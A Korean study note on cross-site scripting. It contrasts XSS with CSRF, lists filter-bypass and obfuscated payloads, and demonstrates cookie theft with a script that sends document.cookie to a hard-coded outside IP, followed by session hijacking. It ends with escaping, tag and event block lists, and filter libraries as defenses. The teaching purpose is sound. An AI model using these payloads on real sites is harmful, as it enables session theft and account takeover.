
### XSS

#### CSRF
- 서버를 공격 대상으로 한다.
- 로그인된 사용자나 관리자가 서버에게 위조된 요청을 보낸다.


#### XSS
- 사용자를 공격 대상으로 한다.
- cookie를 비롯하여 화면상에 보이는 모든 정보 수집하거나 변조한다.
- 스크립트를 삽입하여 작동한다.

#### 공격법
- 스크립트 태그 : &lt;script&gt;alert('XSS');&lt;/script&gt;
- 자바스크립트 태그 : &lt;a href="javascript:alert('XSS')"&gt;XSS&lt;/a&gt;
- 이벤트 속성 : &lt;img src="#" onerror="alert('XSS')" /&gt;
- 블랙리스트 우회 : &lt;ruby oncopy="alert('XSS')"&gt;XSS&lt;/ruby&gt;
	(알려지지 않은 태그와 속성들을 사용)
- 내용 난독화

    &lt;a href="&#x6A ;&#x61 ;&#x76 ;&#x61 ;&#x73 ;&#xA ;&#x63 ;
    &#x72 ;&#x69 ;&#x70 ;&#x74 ;&#xA ;&#x3A ;&#xA ;&#x61 ;
    &#x6C ;&#x65 ;&#x72 ;&#x74 ;&#xA ;&#x28 ;&#x27 ;&#x58 ;
    &#x53 ;&#x53 ;&#x27 ;&#x29 ;"&gt;XSS&lt;/a&gt;
    
    &lt;a href="javas cript : alert ('XSS')&gt;XSS&lt;/a&gt;

> 사례1) 쿠키 훔치기
> 사례2) 거짓 페이지 보이기

#### XSS 공격 시나리오
1. 악의의 사용자는 유료 회원용 게시판에 관심을 끌만한 제목으로 글을 등록합니다.
   이때 사용자의 쿠키정보를 훔쳐내는 악성코드를 삽입합니다.
   물론 사용자는 이 글을 봐도 자신의 정보가 빠져 나갔는지 알 수 없게 하겠지요.
2. 선의의 사용자는 그 글을 읽기 위해 사이트에 로그인을 하고 해당 게시물에 접근합니다.
3. 게시물을 보는 순간 악성 스크립트가 실행되어 선의의 사용자의 정보가 지정된 서버로 고스란히 전송 됩니다.
4. 기다리고 있던 악의의 사용자는 이 정보를 취득하여 사이트에 불법 로그인을 합니다.


#### 보통 웹사이트에서 로그인을 처리하는 과정
- http는 연결을 유지하지 않는 Stateless 특성을 가진다.
- 방금 요청한 사용자를 구분하기 위해 웹서버는 세션ID를 사용한다

![enter image description here](https://raw.githubusercontent.com/hanseonghye/finalFirstTeamInCafe24/master/img/%EC%9C%A4%EB%AF%BC%ED%98%B8/xss/img01.JPG)


1. 사용자가 웹서버에 로그인 요청
2. 웹서버가 세션ID를 만들고 포함하여 응답
3. 사용자는 세션ID를 쿠키에 저장
4. 다음 요청시 세션ID가 쿠키와 함께 전달되어 사용자를 식별

#### 세션 변조를 통한 불법 로그인
- 위에 있었던 시나리오대로라면 쿠키에 있는 값을 수집한 상태이다.
- 웹 서버에 일단 접속한다.
- 불법 수집한 쿠키에 있는 세션ID를 크롬의 쿠키 편집 툴을 이용해서 변경한다.
- 그 상태로 웹 서버에 다시 접속하면 수집당한 사용자로 로그인되어있을 것이다.
- 만약 사용자가 아니라 현재 접속 중인 관리자의 세션ID 였다면 문제가 심각해진다.

![enter image description here](https://raw.githubusercontent.com/hanseonghye/finalFirstTeamInCafe24/master/img/%EC%9C%A4%EB%AF%BC%ED%98%B8/xss/img02.JPG)

#### 실제 적용해보기

![enter image description here](https://raw.githubusercontent.com/hanseonghye/finalFirstTeamInCafe24/master/img/%EC%9C%A4%EB%AF%BC%ED%98%B8/xss/img03.JPG)

- 먼저 스크립트가 동작하는지 확인하기 위해 간단한 alert() 스크립트를 추가한다.
	<script>alert('동작하나?')</script>

![enter image description here](https://raw.githubusercontent.com/hanseonghye/finalFirstTeamInCafe24/master/img/%EC%9C%A4%EB%AF%BC%ED%98%B8/xss/img04.JPG)

- 동작을 한다면 xss공격이 가능하다.

![enter image description here](https://raw.githubusercontent.com/hanseonghye/finalFirstTeamInCafe24/master/img/%EC%9C%A4%EB%AF%BC%ED%98%B8/xss/img05.JPG)


- http://118.32.200.23/test_xss/index.php 라는 경로에 파라미터로 쿠키를 전달한다면 쿠키, 접속자아이피, 날짜를 다른 DB에 저장하도록 만들었다.
- 다음 스크립트를 넣어서 접속 시 팝업창으로 쿠키와 함께 해커의 사이트에 접속하도록 한다.
	<script>
		window.open('http://118.32.200.23/test_xss/index.php?cookies='+document.cookie,'','width=10, height=10');
	</script>

![enter image description here](https://raw.githubusercontent.com/hanseonghye/finalFirstTeamInCafe24/master/img/%EC%9C%A4%EB%AF%BC%ED%98%B8/xss/img06.JPG)

- 이제 접속되면 순식간에 팝업창이 떴다가 사라져서 사용자는 자신의 쿠키정보가 수집되었는지 모른다.

![enter image description here](https://raw.githubusercontent.com/hanseonghye/finalFirstTeamInCafe24/master/img/%EC%9C%A4%EB%AF%BC%ED%98%B8/xss/img07.JPG)

- 해커는 자신의 DB에서 수집된 쿠키정보를 확인한다.

![enter image description here](https://raw.githubusercontent.com/hanseonghye/finalFirstTeamInCafe24/master/img/%EC%9C%A4%EB%AF%BC%ED%98%B8/xss/img08.JPG)

- 쿠키편집 툴로 세션을 바꿔주고 새로고침을 하면 다음과 같이 로그인되어 있을 것이다.

![enter image description here](https://raw.githubusercontent.com/hanseonghye/finalFirstTeamInCafe24/master/img/%EC%9C%A4%EB%AF%BC%ED%98%B8/xss/img09.JPG)

### 차단 방법 : 입력필터
- 적당한 XSS 필터를 만든 뒤, web.xml에 선언하여 모든 파라미터가 해당 필터를 거치도록 하는것 만으로도 좋은 효과를 볼 수 있다.

#### 필터제작
- <와 >를 각각 &lt ; 와 &gt ;로 이스케이프 처리된 텍스트로 변환하면 html 코드로 인식 못한다.
- 이스케이프 처리가 되면 게시판 글쓰기에 사용된 태그들도 html 코드로 인식을 못할수도 있다.
- 스크립트를 사용하지 못하도록 script, iframe, img 등과 같은 태그와 javascript:, onclick, onmouseover, onmouserelease 등의 이벤트를 사용하지 못하도록 한다.

#### 라이브러리 이용
- 기존에 있던 라이브러리를 가져다 사용해도 좋다. 개인이나 소규모 단체가 만든 것 보다는, 전문적인 보안 업체나 거대 기업에서 만든 것이 공신력있고 편하기 때문이다. 사용할만한 것으로는 OWASP Antisamy이나 NAVER Lucy XSS Filter, ESAPI 등을 이용하는 방법이 있다.

- java에서 lucy xss filter 적용법 : https://blog.naver.com/yjhyjh5369/221448307797

#### BBCode 사용
- XSS 사용자가 게시판에 태그를 작성하면서 생기는 보안 이슈이기 때문에 모든 사용자의 입력에 태그를 못 쓰게 한다면 게시글을 꾸밀 수 없는 문제가 발생된다.
- html과 유사하지만 다른 BBCode 로 정해진 태그만 사용하도록 지원해서 문제를 해결
- 사용자의 입력 중에 BBCode를 제외한 모든 태그는 필터링 하면 된다.

![enter image description here](https://raw.githubusercontent.com/hanseonghye/finalFirstTeamInCafe24/master/img/%EC%9C%A4%EB%AF%BC%ED%98%B8/xss/img10.JPG)

